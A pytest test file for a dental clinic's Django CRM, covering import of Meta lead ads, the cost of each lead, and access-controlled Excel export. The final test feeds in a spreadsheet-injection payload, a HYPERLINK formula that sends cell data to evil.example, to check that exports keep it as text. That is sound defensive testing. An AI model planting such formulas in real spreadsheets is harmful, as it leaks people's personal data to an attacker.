"""Meta (E2–E3) against a fake Graph API: connecting, importing leads once, duplicates, spend and lead cost."""

from datetime import date, datetime, timedelta, timezone as dt_tz
from decimal import Decimal

import pytest
from django.urls import reverse

from apps.marketing import meta, services
from apps.marketing.models import AdSpend, MetaConnection, MetaForm, SyncRun
from apps.people.models import Lead, Note, Person

pytestmark = pytest.mark.django_db
D = Decimal
TOKEN = "fake-system-user-token"
# a lead from a few days ago: the regular sync only imports the last 90 days, so a fixed date would expire
RECENT = datetime.now(dt_tz.utc).replace(hour=10, minute=0, second=0, microsecond=0) - timedelta(days=5)
RECENT_META = RECENT.strftime("%Y-%m-%dT%H:%M:%S+0000")



@pytest.fixture(autouse=True)
def no_fixed_price_groups(request):
    """The general tests read spend from Meta only; the clinic's fixed price for Dream Dental IT has its own test."""
    if "fixed_cost" not in request.node.name:
        from apps.marketing.models import CampaignGroup

        CampaignGroup.objects.update(cost_per_lead=None, spent_before=None, counted_from=None)
def lead_data(n, **extra):
    data = {
        "id": f"9{n:04d}", "created_time": timezone_now_text(), "platform": "ig", "form_id": "F1",
        "campaign_id": "C1", "campaign_name": "Implants Italia", "adset_id": "S1", "adset_name": "Bari 35-65",
        "ad_id": "A1", "ad_name": "Video 1",
        "field_data": [{"name": "full_name", "values": [f"mario.rossi{n}"]}, {"name": "phone_number", "values": ["+39 345 123 45" + f"{n:02d}"]},
                       {"name": "email", "values": [f"m{n}@example.com"]}, {"name": "quale_trattamento", "values": ["impianti"]}],
    }
    data.update(extra)
    return data


class FakeGraph:
    """Answers like Meta for the few paths the CRM uses."""

    def __init__(self, leads=(), insights=()):
        self.leads, self.insights, self.calls = list(leads), list(insights), []

    def get(self, path, token, **params):
        self.calls.append((path, params))
        if token not in (TOKEN, "page-token"):
            raise meta.MetaError("Invalid OAuth access token.")
        if path == "me/accounts":
            return {"data": [{"id": "P1", "name": "Dream Dental Clinic"}]}
        if path == "P1":
            return {"access_token": "page-token"}
        if path == "P1/leadgen_forms":
            return {"data": [{"id": "F1", "name": "Implants form", "status": "ACTIVE", "leads_count": 669, "expired_leads_count": 244}]}
        if path == "F1/leads":
            return {"data": self.leads}
        if path.endswith("/insights"):
            return {"data": self.insights}
        raise meta.MetaError(f"unknown path {path}")


@pytest.fixture
def graph(monkeypatch):
    fake = FakeGraph(leads=[lead_data(1), lead_data(2, platform="fb")])
    monkeypatch.setattr(meta, "get", fake.get)
    return fake


@pytest.fixture
def connected(graph):
    services.connect(TOKEN, "1234567")
    services.refresh_forms()
    return MetaConnection.get()


def test_connect_stores_the_key_encrypted_and_finds_page_and_forms(connected):
    assert connected.page_id == "P1" and connected.ad_account_id == "act_1234567"
    assert connected.token == TOKEN and TOKEN not in connected.token_encrypted
    assert list(MetaForm.objects.values_list("name", flat=True)) == ["Implants form"]


def test_wrong_key_is_refused(graph):
    with pytest.raises(meta.MetaError):
        services.connect("wrong")
    assert not MetaConnection.get().is_connected


def test_leads_are_imported_once_with_attribution_and_answers(connected, graph):
    run = services.sync_leads()
    assert run.ok and run.count == 2
    lead = Lead.objects.get(external_id="meta:90001")
    assert (lead.campaign_name, lead.adset_name, lead.ad_name, lead.platform, lead.source.name) == (
        "Implants Italia", "Bari 35-65", "Video 1", "ig", "Instagram ad")
    person = lead.person
    assert person.phone == "+393451234501" and person.first_name == "Mario" and person.social_handle == "mario.rossi1"
    assert "Quale trattamento: impianti" in Note.objects.get(person=person).text
    assert services.sync_leads().count == 0  # the second run finds nothing new
    assert Lead.objects.count() == 2


def test_known_phone_joins_the_existing_person(connected, graph):
    existing = Person.objects.create(first_name="Mario", last_name="Rossi", phone="+393451234501")
    services.sync_leads()
    assert Lead.objects.get(external_id="meta:90001").person == existing
    assert Person.objects.filter(phone="+393451234501").count() == 1


def test_a_meta_problem_is_logged_and_shown(connected, graph, monkeypatch):
    def broken(*a, **k):
        raise meta.MetaError("Error validating access token: session has expired")
    monkeypatch.setattr(meta, "get", broken)
    run = services.sync_leads()
    assert not run.ok and "expired" in MetaConnection.get().last_error
    assert SyncRun.objects.filter(ok=False).exists()


def test_spend_sync_and_lead_cost(connected, graph):
    from datetime import timedelta
    from django.utils import timezone

    # Spend on two days of the month the test leads arrive in (they arrive "now"), so the test works on any date.
    day1 = timezone.localdate().replace(day=1)
    day2 = day1 + timedelta(days=1)
    graph.insights = [
        {"campaign_id": "C1", "campaign_name": "Implants Italia", "date_start": day1.isoformat(), "spend": "60.00",
         "impressions": "5000", "clicks": "120", "account_currency": "EUR", "actions": [{"action_type": "lead", "value": "2"}]},
        {"campaign_id": "C1", "campaign_name": "Implants Italia", "date_start": day2.isoformat(), "spend": "40.00",
         "impressions": "3000", "clicks": "80", "account_currency": "EUR"},
    ]
    services.sync_leads()
    assert services.sync_spend().ok
    services.sync_spend()  # re-reading the same days updates, never duplicates
    assert AdSpend.objects.count() == 2 and AdSpend.objects.get(date=day1).platform_leads == 2
    lead = Lead.objects.get(external_id="meta:90001")
    assert services.lead_cost(lead) == D("50.00")  # €100 that month ÷ 2 leads
    report = services.campaigns(*services._month(day1))
    assert report["totals"]["spend"] == D("100.00") and report["totals"]["cost_per_lead"] == D("50.00")


def test_nothing_happens_until_connected(graph):
    assert services.sync_leads() is None and services.sync_spend() is None


def test_pages(client, django_user_model, connected):
    staff = django_user_model.objects.create_user("admin2", password="x" * 12, is_staff=True, is_superuser=True)
    client.force_login(staff)
    page = client.get(reverse("marketing:meta")).content.decode()
    assert "Dream Dental Clinic" in page and TOKEN not in page
    AdSpend.objects.create(source="manual", campaign_name="Google – implants", spend=D("200"), date=date.today())
    html = client.get(reverse("marketing:campaigns")).content.decode()
    assert "Google – implants" in html
    finances = client.get(reverse("finance:overview")).content.decode()
    assert "Advertising (Meta and others)" not in finances  # Finances is everyday money; ads are on Campaigns


def test_meta_settings_are_for_administrators_only(client, django_user_model):
    client.force_login(django_user_model.objects.create_user("plain", password="x" * 12))
    assert client.get(reverse("marketing:meta")).status_code == 404


def test_a_failing_part_stays_visible_when_another_part_works(connected, graph, monkeypatch):
    original = graph.get

    def forms_refused(path, token, **params):
        if path.endswith("leadgen_forms"):
            raise meta.MetaError("(#200) Requires pages_manage_ads permission to manage the object")
        return original(path, token, **params)
    monkeypatch.setattr(meta, "get", forms_refused)
    services.refresh_forms()
    services.sync_spend()  # works
    assert [r.kind for r in services.problems()] == ["forms"]
    assert "pages_manage_ads" in MetaConnection.get().last_error


def test_changing_only_the_key_keeps_the_ad_account(connected):
    services.connect(TOKEN)
    assert MetaConnection.get().ad_account_id == "act_1234567"


def test_custom_questions_in_other_languages_are_recognised(connected, graph):
    graph.leads = [{"id": "77", "created_time": RECENT_META, "form_id": "F1", "field_data": [
        {"name": "nom_complet", "values": ["Claire Dubois"]}, {"name": "numéro_whatsapp", "values": ["+33 6 12 34 56 78"]},
        {"name": "pays", "values": ["France"]}, {"name": "inbox_url", "values": ["https://example.com/inbox"]}]}]
    services.sync_leads()
    person = Lead.objects.get(external_id="meta:77").person
    assert (person.first_name, person.last_name, person.phone) == ("Claire", "Dubois", "+33612345678")
    note = Note.objects.get(person=person).text
    assert "Pays: France" in note and "Claire" not in note


def test_refill_fills_only_empty_fields_of_earlier_imports(connected, graph):
    graph.leads = [{"id": "78", "created_time": RECENT_META, "form_id": "F1",
                    "field_data": [{"name": "whatsapp_number", "values": ["+39 333 111 2222"]}]}]
    services.sync_leads()
    lead = Lead.objects.get(external_id="meta:78")
    lead.person.first_name = "Typed in CRM"
    lead.person.save()
    graph.leads[0]["field_data"].append({"name": "full_name", "values": ["Luca Bianchi"]})
    services.refill_from_meta()
    lead.person.refresh_from_db()
    assert lead.person.first_name == "Typed in CRM" and lead.person.phone == "+393331112222"
    assert Lead.objects.filter(external_id="meta:78").count() == 1


def test_leads_without_campaign_are_grouped_by_form(connected, graph):
    graph.leads = [{"id": "79", "created_time": RECENT_META, "form_id": "F1",
                    "field_data": [{"name": "full_name", "values": ["A B"]}]}]
    services.sync_leads()
    names = [r["name"] for r in services.campaigns(RECENT.date().replace(day=1), RECENT.date())["rows"]]
    assert "Form: Implants form" in names


def test_only_the_last_90_days_are_imported_by_the_regular_sync(connected, graph):
    from datetime import timedelta

    from django.utils import timezone

    recent = (timezone.now() - timedelta(days=3)).strftime("%Y-%m-%dT%H:%M:%S+0000")
    old = (timezone.now() - timedelta(days=100)).strftime("%Y-%m-%dT%H:%M:%S+0000")
    graph.leads = [lead_data(5, created_time=recent), lead_data(6, created_time=old)]
    services.sync_leads()
    assert list(Lead.objects.values_list("external_id", flat=True)) == ["meta:90005"]
    filtering = next(p for path, p in graph.calls if path == "F1/leads")["filtering"]
    assert filtering[0]["field"] == "time_created"


def test_removing_old_imports_keeps_anything_worked_on(connected, graph):
    from datetime import timedelta

    from django.utils import timezone

    from apps.people.models import FollowUp

    services.sync_leads()  # the fixture leads are from 20.10.2026
    old = Lead.objects.get(external_id="meta:90001")
    worked = Lead.objects.get(external_id="meta:90002")
    for lead in (old, worked):
        lead.received_at = timezone.now() - timedelta(days=30)
        lead.save()
    FollowUp.objects.create(person=worked.person, due_on=timezone.localdate())
    assert services.remove_old_imports(14) == (1, 1)
    assert not Person.objects.filter(pk=old.person_id).exists() and Lead.objects.filter(pk=worked.pk).exists()


def test_leads_list_campaign_filter(client, django_user_model, connected, graph):
    graph.leads = [lead_data(1), {"id": "80", "created_time": lead_data(1)["created_time"], "form_id": "F1",
                                  "field_data": [{"name": "full_name", "values": ["Nina Form"]}]}]
    graph.leads[0]["created_time"] = graph.leads[1]["created_time"] = timezone_now_text()
    services.sync_leads()
    client.force_login(django_user_model.objects.create_user("c", password="x" * 12, is_staff=True))
    page = client.get(reverse("people:lead_list"), {"campaign": "f:F1"}).content.decode()
    assert "Nina Form" in page and "Mario" not in page and "Form: Implants form (1)" in page
    page = client.get(reverse("people:lead_list"), {"campaign": "c:C1"}).content.decode()
    assert "Mario" in page and "Nina Form" not in page


def timezone_now_text():
    from django.utils import timezone

    return timezone.now().strftime("%Y-%m-%dT%H:%M:%S+0000")


def test_lead_cost_on_the_patient_and_ads_not_in_finances(connected, graph):
    from apps.finance.services import clinic_overview, summary

    graph.insights = [{"campaign_id": "C1", "campaign_name": "Implants Italia", "date_start": timezone_now_text()[:10],
                       "spend": "80.00", "account_currency": "EUR"}]
    services.sync_leads()
    services.sync_spend()
    person = Lead.objects.get(external_id="meta:90001").person
    from apps.people.services import make_patient

    make_patient(person)
    groups = {g["group"]: g["totals"] for g in summary(person)}
    assert "acquisition" not in groups  # P2f: not on the patient's Money tab (owner, 2026-12-13) ...
    assert services.person_lead_cost(person) == D("40.00")  # ... it stays on Campaigns: €80 ÷ 2 leads
    assert clinic_overview("all")["costs"] == D("0")  # advertising is counted on Campaigns, not in Finances


def test_names_in_decorative_letters_become_plain(connected, graph):
    graph.leads = [{"id": "78", "created_time": RECENT_META, "form_id": "F1", "field_data": [
        {"name": "full_name", "values": ["𝑮𝒊𝒐𝒓𝒈𝒊𝒂  𝑹𝒐𝒔𝒔𝒊"]}, {"name": "phone_number", "values": ["+39 333 111 9999"]}]}]
    services.sync_leads()
    person = Lead.objects.get(external_id="meta:78").person
    assert (person.first_name, person.last_name) == ("Giorgia", "Rossi")


def test_every_euro_of_spend_lands_on_exactly_one_lead():
    from datetime import date, datetime
    from decimal import Decimal as D

    from django.utils import timezone

    from apps.marketing.models import AdSpend, CampaignGroup, MetaForm

    CampaignGroup.objects.filter(name="Dream Dental IT").update(cost_per_lead=None, spent_before=None, counted_from=None)
    MetaForm.objects.create(form_id="F-IT", name="Dream Dental IT 09 2026")  # spend read from Meta, shared out
    october = timezone.make_aware(datetime(2026, 10, 10, 12))
    deni = [Lead.objects.create(person=Person.objects.create(first_name=f"D{i}"), campaign_name="Dream Dental Deni",
                                received_at=october) for i in range(3)]
    it_form = [Lead.objects.create(person=Person.objects.create(first_name=f"I{i}"), form_id="F-IT", received_at=october)
               for i in range(2)]
    AdSpend.objects.create(campaign_name="Dream Dental Deni", date=date(2026, 10, 5), spend=D("100.00"), spend_eur=D("100.00"))
    AdSpend.objects.create(campaign_name="IT - implants October", date=date(2026, 10, 5), spend=D("50.01"), spend_eur=D("50.01"))
    costs = services.month_costs(date(2026, 10, 1), date(2026, 10, 31))
    assert [costs[lead.pk] for lead in deni] == [D("33.33"), D("33.33"), D("33.34")]
    assert sorted(costs[lead.pk] for lead in it_form) == [D("25.00"), D("25.01")]  # IT spend shared by IT form leads
    assert sum(costs.values()) == D("150.01")
    groups = {g["name"]: g for g in services.campaign_groups()}
    assert groups["Dream Dental Deni"]["cost_per_lead"] == D("33.33") and groups["Dream Dental IT"]["leads"] == 2
    assert services.lead_origin(it_form[0].person)["group"] == "Dream Dental IT"
    assert CampaignGroup.objects.count() == 2


def test_fixed_cost_per_lead_group_dream_dental_it():
    from datetime import date, datetime
    from decimal import Decimal as D

    from django.utils import timezone

    from apps.marketing.models import CampaignGroup, MetaForm

    it = CampaignGroup.objects.get(name="Dream Dental IT")
    assert (it.cost_per_lead, it.spent_before, it.counted_from) == (D("4.00"), None, date(2026, 10, 27))  # €553 dropped 28.10
    MetaForm.objects.create(form_id="F-IT2", name="Dream Dental IT 09 2026")
    before = Lead.objects.create(person=Person.objects.create(first_name="Old"), form_id="F-IT2",
                                 received_at=timezone.make_aware(datetime(2026, 10, 20, 9)))
    after = [Lead.objects.create(person=Person.objects.create(first_name=f"New{i}"), form_id="F-IT2",
                                 received_at=timezone.make_aware(datetime(2026, 10, 28, 9))) for i in range(3)]
    assert services.lead_cost(before) == D("4.00") and services.lead_cost(after[0]) == D("4.00")
    assert services.ad_spend_total() == 4 * D("4.00")  # €4 × every IT lead, old ones included; nothing else
    assert services.past_ad_spend() == 0
    assert services.ad_spend_total(date(2026, 11, 1), date(2026, 11, 30)) == 0
    group = next(g for g in services.campaign_groups() if g["name"] == "Dream Dental IT")
    assert (group["spend"], group["past"], group["cost_per_lead"], group["leads"]) == (D("16.00"), 0, D("4.00"), 4)
    assert group["cost_per_patient"] is None  # no patients yet: the past expense never inflates per-lead figures


def test_campaigns_page_shows_all_ads_ever_to_the_cent(client, django_user_model):
    from datetime import date
    from decimal import Decimal as D

    from django.urls import reverse

    from apps.marketing.models import AdSpend

    client.force_login(django_user_model.objects.create_user("boss", password="x" * 12, is_staff=True, is_superuser=True))
    AdSpend.objects.create(campaign_name="Dream Dental Deni", date=date(2026, 10, 5), spend=D("269.71"), spend_eur=D("269.71"))
    page = client.get(reverse("marketing:campaigns"), {"period": "all"}).content.decode()
    assert "€269.71" in page and "All ads ever" in page


def test_meta_imports_and_their_notes_are_not_in_the_history_of_changes():
    from apps.audit.models import AuditLog

    before = AuditLog.objects.count()
    services.import_lead({"id": "HIST1", "created_time": "2026-10-20T09:00:00+0000", "form_id": "F1",
                          "field_data": [{"name": "full_name", "values": ["Lia Neri"]}, {"name": "quale_trattamento", "values": ["impianti"]}]})
    lead = Lead.objects.get(external_id="meta:HIST1")
    assert "impianti" in lead.person.person_notes.get().text
    assert AuditLog.objects.count() == before


def test_import_everything_marks_older_leads_old_and_keeps_every_answer(connected, graph):
    from datetime import timedelta

    from apps.marketing.models import MetaConnection

    services.sync_leads()
    newest = Lead.objects.order_by("received_at").first()
    older = (newest.received_at - timedelta(days=30)).strftime("%Y-%m-%dT%H:%M:%S+0000")
    graph.leads.append(lead_data(3, created_time=older))
    run = services.import_everything()
    assert run.ok and run.count == 1
    old = Lead.objects.get(external_id="meta:90003")
    assert old.is_old and old.person.tags.filter(name="Old").exists()
    assert old.form_answers["quale_trattamento"] == "impianti" and old.form_answers["full_name"] == "mario.rossi3"
    assert not Lead.objects.get(external_id="meta:90001").is_old
    assert MetaConnection.get().old_before == newest.received_at
    assert services.import_everything().count == 0  # never doubled


def test_excel_of_every_lead_owner_only_with_every_question_and_no_campaign(client, django_user_model):
    import io

    from openpyxl import load_workbook

    services.import_lead(lead_data(7))
    admin = django_user_model.objects.create_user("adm", password="x" * 12, is_staff=True)
    client.force_login(admin)
    assert client.get(reverse("people:lead_excel")).status_code == 403  # ID9: unless the Owner gives "export"
    assert reverse("people:lead_excel") not in client.get(reverse("people:lead_list")).content.decode()
    client.force_login(django_user_model.objects.create_user("own", password="x" * 12, is_staff=True, is_superuser=True))
    assert client.get(reverse("people:lead_excel")).url.endswith(reverse("core:data") + "#leads")
    page = client.get(reverse("core:data")).content.decode()
    assert 'name="col" value="nationality" checked' in page and 'name="q" value="Quale trattamento" checked' in page
    from apps.marketing.lead_excel import COLUMNS

    response = client.get(reverse("people:lead_excel"), {"download": "1", "which": "all", "q": ["Quale trattamento"],
                                                         "col": [k for k, _l in COLUMNS]})
    sheet = load_workbook(io.BytesIO(b"".join(response.streaming_content))).active
    rows = [[c.value for c in row] for row in sheet.iter_rows()]
    head, row = rows[0], dict(zip(rows[0], rows[1]))
    assert "Quale trattamento" in head and row["Quale trattamento"] == "impianti"
    assert row["Phone"] == "+393451234507" and row["Email"] == "m7@example.com" and row["Facebook or Instagram"] == "Instagram"
    every_cell = " ".join(str(v) for r in rows for v in r if v is not None)
    assert "Implants Italia" not in every_cell and "Bari 35-65" not in every_cell and "Video 1" not in every_cell
    assert "Page" not in head and "Campaign" not in head and "Dream Dental" not in every_cell  # never a campaign or group
    assert "Full name" not in head and "Phone number" not in head  # already their own columns


def test_meta_page_shows_per_form_what_meta_counts_and_what_is_in_the_crm(connected, client, django_user_model):
    services.import_lead(lead_data(8))
    client.force_login(django_user_model.objects.create_user("own2", password="x" * 12, is_staff=True, is_superuser=True))
    html = client.get(reverse("marketing:meta")).content.decode()
    row = html.split("Implants form")[1].split("</tr>")[0]
    assert "669" in row and "244" in row and ">1</td>" in row and "Dream Dental Clinic" in row


FRENCH_CSV = """id,created_time,ad_id,ad_name,adset_id,adset_name,campaign_id,campaign_name,form_id,form_name,is_organic,platform,nom_complet,e-mail,numéro_whatsapp,pays,lead_status
1370124156178669,2026-09-26T10:44:21-07:00,1,,2,,3,,1670849128167677,Form CTA Off,false,fb,Marie Louise Furio,htelise@example.net,+33656724383,FR,complete
28884602697810586,2026-09-19T13:24:59-07:00,,,,,,,1670849128167677,Form CTA Off,false,fb,<test lead: dummy data for nom_complet>,test@meta.com,<test lead: dummy data for numéro_whatsapp>,<test lead: dummy data for pays>,complete
"""
IT_CSV = """id,created_time,ad_id,ad_name,adset_id,adset_name,campaign_id,campaign_name,form_id,form_name,is_organic,platform,di_quanti_denti_hai_bisogno?,email,full_name,phone_number,lead_status
1177773675235500,2026-09-20T17:40:30-07:00,1,,2,,3,,1526338646175183,Dream Dental IT 09 2026 (v1),false,fb,Entrambe le arcate,miky@example.com,Michelina Amenta,+393758239514,complete
"""


def test_meta_csv_files_older_for_the_owner_only_old_for_dental(client, django_user_model):
    from django.core.files.uploadedfile import SimpleUploadedFile
    from django.utils import timezone

    from apps.marketing.models import MetaConnection

    conn = MetaConnection.get()
    conn.old_before = timezone.now()
    conn.save()
    done = services.import_csv([SimpleUploadedFile("Form_CTA_Off.csv", FRENCH_CSV.encode()),
                                SimpleUploadedFile("IT.csv", IT_CSV.encode())])
    assert (done["added"], done["older"], done["old"], done["tests"]) == (2, 1, 1, 1)
    older = Lead.with_older.get(external_id="meta:1370124156178669")
    assert older.is_older and older.person.owner_only and older.person.nationality == "France"
    assert older.form_answers["pays"] == "FR" and older.received_at.day == 26
    it = Lead.objects.get(external_id="meta:1177773675235500")
    assert it.is_old and not it.is_older and it.form_answers["di_quanti_denti_hai_bisogno?"] == "Entrambe le arcate"
    assert services.import_csv([SimpleUploadedFile("IT.csv", IT_CSV.encode())])["already"] == 1  # never doubled
    assert not Lead.objects.filter(is_older=True).exists()  # Today, board, Campaigns and Finances never see them

    admin = django_user_model.objects.create_user("adm3", password="x" * 12, is_staff=True)
    client.force_login(admin)
    assert client.get(reverse("people:detail", args=[older.person_id])).status_code == 404
    assert "Marie Louise" not in client.get(reverse("people:lead_list"), {"status": "all"}).content.decode()
    assert "Marie Louise" not in client.get(reverse("people:lead_list"), {"status": "older"}).content.decode()
    assert "Marie Louise" not in client.get(reverse("people:search"), {"q": "Marie"}).content.decode()
    client.force_login(django_user_model.objects.create_user("own3", password="x" * 12, is_staff=True, is_superuser=True))
    assert client.get(reverse("people:detail", args=[older.person_id])).status_code == 200
    assert "Marie Louise" in client.get(reverse("people:lead_list"), {"status": "older"}).content.decode()


def test_the_regular_sync_marks_leads_from_before_the_crm_old(connected, graph):
    from datetime import timedelta

    from django.utils import timezone

    from apps.marketing.models import MetaConnection

    conn = MetaConnection.get()
    conn.old_before = timezone.now() - timedelta(days=10)
    conn.save()
    older = (timezone.now() - timedelta(days=30)).strftime("%Y-%m-%dT%H:%M:%S+0000")
    graph.leads = [lead_data(11), lead_data(12, created_time=older)]
    services.sync_leads()
    assert Lead.objects.get(external_id="meta:90012").is_old and not Lead.objects.get(external_id="meta:90011").is_old


def test_csv_lead_with_another_id_but_same_person_and_time_is_not_doubled():
    from django.core.files.uploadedfile import SimpleUploadedFile

    services.import_lead({"id": "API1", "created_time": "2026-09-21T00:40:30+0000", "form_id": "F9",
                          "field_data": [{"name": "full_name", "values": ["Michelina Amenta"]},
                                         {"name": "phone_number", "values": ["+393758239514"]}]})
    csv_row = IT_CSV.replace("2026-09-20T17:40:30-07:00", "2026-09-20T17:40:30-07:00")  # same second as the API lead
    done = services.import_csv([SimpleUploadedFile("IT.csv", csv_row.encode())])
    assert done["already"] == 1 and done["added"] == 0 and Lead.with_older.count() == 1


def test_export_filters_by_date_nationality_and_campaign_group():
    from datetime import date

    from apps.marketing import lead_excel
    from apps.marketing.models import CampaignGroup

    services.import_lead(lead_data(21, created_time="2026-09-10T09:00:00+0000"))
    services.import_lead(lead_data(22, created_time="2026-10-10T09:00:00+0000", campaign_name="Dream Dental IT"))
    it = CampaignGroup.objects.get(name="Dream Dental IT")
    ids = lambda leads: sorted(lead.external_id for lead in leads)  # noqa: E731
    assert ids(lead_excel.filtered(start=date(2026, 10, 1))) == ["meta:90022"]
    assert ids(lead_excel.filtered(end=date(2026, 9, 30))) == ["meta:90021"]
    assert ids(lead_excel.filtered(group=str(it.pk))) == ["meta:90022"]
    assert ids(lead_excel.filtered(group="form:F1")) == ["meta:90021"]  # every other campaign by its own form
    assert ids(lead_excel.filtered(nationality="Italy")) == ["meta:90021", "meta:90022"]
    assert lead_excel.filtered(nationality="France") == []


def test_exported_people_are_marked_and_can_be_left_out(client, django_user_model):
    import io

    from openpyxl import load_workbook

    from apps.marketing import lead_excel
    from apps.people.models import Person

    services.import_lead(lead_data(31))
    services.import_lead(lead_data(32))
    sheet = load_workbook(lead_excel.workbook()[0]).active
    head = [c.value for c in sheet[1]]
    assert [r[head.index("Already exported")].value for r in sheet.iter_rows(min_row=2)] == ["no", "no"]
    assert Person.objects.filter(exported_at__isnull=False).count() == 2
    sheet = load_workbook(lead_excel.workbook()[0]).active
    assert all(r[head.index("Already exported")].value != "no" for r in sheet.iter_rows(min_row=2))  # the date of the first
    services.import_lead(lead_data(33))
    assert [lead.external_id for lead in lead_excel.filtered(not_exported=True)] == ["meta:90033"]

    person = Person.objects.filter(exported_at__isnull=False).first()
    client.force_login(django_user_model.objects.create_user("own5", password="x" * 12, is_staff=True, is_superuser=True))
    assert f"{person.initials}%" in client.get(reverse("people:lead_list"), {"status": "all"}).content.decode()
    client.force_login(django_user_model.objects.create_user("adm5", password="x" * 12, is_staff=True))
    assert f"{person.initials}%" not in client.get(reverse("people:lead_list"), {"status": "all"}).content.decode()


def test_export_takes_several_choices_at_once_and_an_order():
    from apps.marketing import lead_excel

    services.import_lead(lead_data(41, created_time="2026-09-10T09:00:00+0000"))
    services.import_lead(lead_data(42, created_time="2026-10-10T09:00:00+0000"))
    lost = Lead.objects.get(external_id="meta:90042")
    lost.stage = Lead.Stage.LOST
    lost.save()
    ids = lambda leads: [lead.external_id for lead in leads]  # noqa: E731
    assert ids(lead_excel.filtered(which=["new", "lost"], sort="newest")) == ["meta:90042", "meta:90041"]
    assert ids(lead_excel.filtered(which=["lost"])) == ["meta:90042"]
    assert ids(lead_excel.filtered(nationality=["Italy", "France"], sort="oldest")) == ["meta:90041", "meta:90042"]
    assert lead_excel.question_name("di_quanti_denti_hai_bisogno?") == lead_excel.question_name("Di quanti denti hai bisogno?")


def test_a_form_ticked_older_makes_its_leads_older_and_campaigns_have_names():
    from apps.marketing.models import MetaForm
    from apps.people.services import campaign_choices

    MetaForm.objects.create(form_id="FW", name="Webinaire 29 Août-copy")
    services.import_lead(lead_data(51, form_id="FW", campaign_name="", campaign_id="120250947785230531"))
    services.import_lead(lead_data(52))
    form = MetaForm.objects.get(form_id="FW")
    form.is_older = True
    form.save()
    services.apply_older_forms()
    lead = Lead.with_older.get(external_id="meta:90051")
    assert lead.is_older and lead.person.owner_only and not Lead.objects.filter(form_id="FW").exists()
    labels = [label for _v, label, _n in campaign_choices(Lead.with_older.all())[0]]
    assert "Form: Webinaire 29 Août-copy" in labels and "Implants Italia" in labels
    assert not any(label.isdigit() for label in labels)
    form.is_older = False
    form.save()
    services.apply_older_forms()
    assert not Lead.with_older.get(external_id="meta:90051").is_older  # unticked: back for everyone


def test_export_only_the_people_picked_on_the_leads_list(client, django_user_model):
    from apps.marketing import lead_excel

    one, _c = services.import_lead(lead_data(61))
    services.import_lead(lead_data(62))
    assert [lead.external_id for lead in lead_excel.filtered(people=[str(one.person_id)])] == ["meta:90061"]
    client.force_login(django_user_model.objects.create_user("own6", password="x" * 12, is_staff=True, is_superuser=True))
    assert 'class="pick"' in client.get(reverse("people:lead_list"), {"status": "all"}).content.decode()
    page = client.get(reverse("core:data"), {"people": f"{one.person_id}"}).content.decode()
    assert f'name="people" value="{one.person_id}"' in page and "Only the 1 person you selected" in page
    client.force_login(django_user_model.objects.create_user("adm6", password="x" * 12, is_staff=True))
    assert 'class="pick"' not in client.get(reverse("people:lead_list"), {"status": "all"}).content.decode()


def test_patients_and_accepted_preventivi_never_exported_and_preventiv_filter(client, django_user_model):
    from apps.catalogue.models import Service
    from apps.marketing import lead_excel
    from apps.people.services import make_patient
    from apps.quotations import services as quotes

    def preventiv(person, answer):
        version = quotes.create_quotation(person)
        quotes.add_service_line(version, Service.objects.get(name_en="Zirconia crown"), 1)
        quotes.mark_sent(version)
        if answer == "accepted":
            quotes.accept(version)
        elif answer == "declined":
            quotes.decline(version)

    leads = {n: services.import_lead(lead_data(n))[0] for n in (71, 72, 73, 74, 75)}
    make_patient(leads[71].person)
    preventiv(leads[72].person, "accepted")
    preventiv(leads[73].person, "declined")
    preventiv(leads[74].person, "sent")
    ids = lambda found: sorted(lead.external_id for lead in found)  # noqa: E731
    assert ids(lead_excel.filtered()) == ["meta:90073", "meta:90074", "meta:90075"]  # never 71 (patient) or 72 (accepted)
    assert ids(lead_excel.filtered(preventiv=["declined"])) == ["meta:90073"]
    assert ids(lead_excel.filtered(preventiv=["sent", "none"])) == ["meta:90074", "meta:90075"]
    client.force_login(django_user_model.objects.create_user("own7", password="x" * 12, is_staff=True, is_superuser=True))
    counted = client.get(reverse("people:lead_excel"), {"count": "1", "preventiv": "declined"}).json()
    assert counted == {"leads": 1, "people": 1}
    assert leads[73].person.__class__.objects.get(pk=leads[73].person_id).exported_at is None  # counting marks nobody


def test_export_filter_already_exported_or_not():
    from apps.marketing import lead_excel

    first, _c = services.import_lead(lead_data(81))
    lead_excel.workbook(people=[str(first.person_id)])  # exports only the first
    services.import_lead(lead_data(82))
    ids = lambda found: [lead.external_id for lead in found]  # noqa: E731
    assert ids(lead_excel.filtered(exported=["yes"])) == ["meta:90081"]
    assert ids(lead_excel.filtered(exported=["no"])) == ["meta:90082"]
    assert len(lead_excel.filtered(exported=["yes", "no"])) == 2


def test_excel_never_turns_form_text_into_formulas():
    from openpyxl import load_workbook

    from apps.marketing import lead_excel

    services.import_lead(lead_data(91, field_data=[
        {"name": "full_name", "values": ['=HYPERLINK("https://evil.example/?"&E3,"click")']},
        {"name": "phone_number", "values": ["+393451239191"]}, {"name": "quale_trattamento", "values": ["=1+1"]}]))
    sheet = load_workbook(lead_excel.workbook()[0]).active
    cells = [c for row in sheet.iter_rows() for c in row if isinstance(c.value, str) and c.value.startswith("=")]
    assert cells and all(c.data_type == "s" for c in cells)  # kept as text
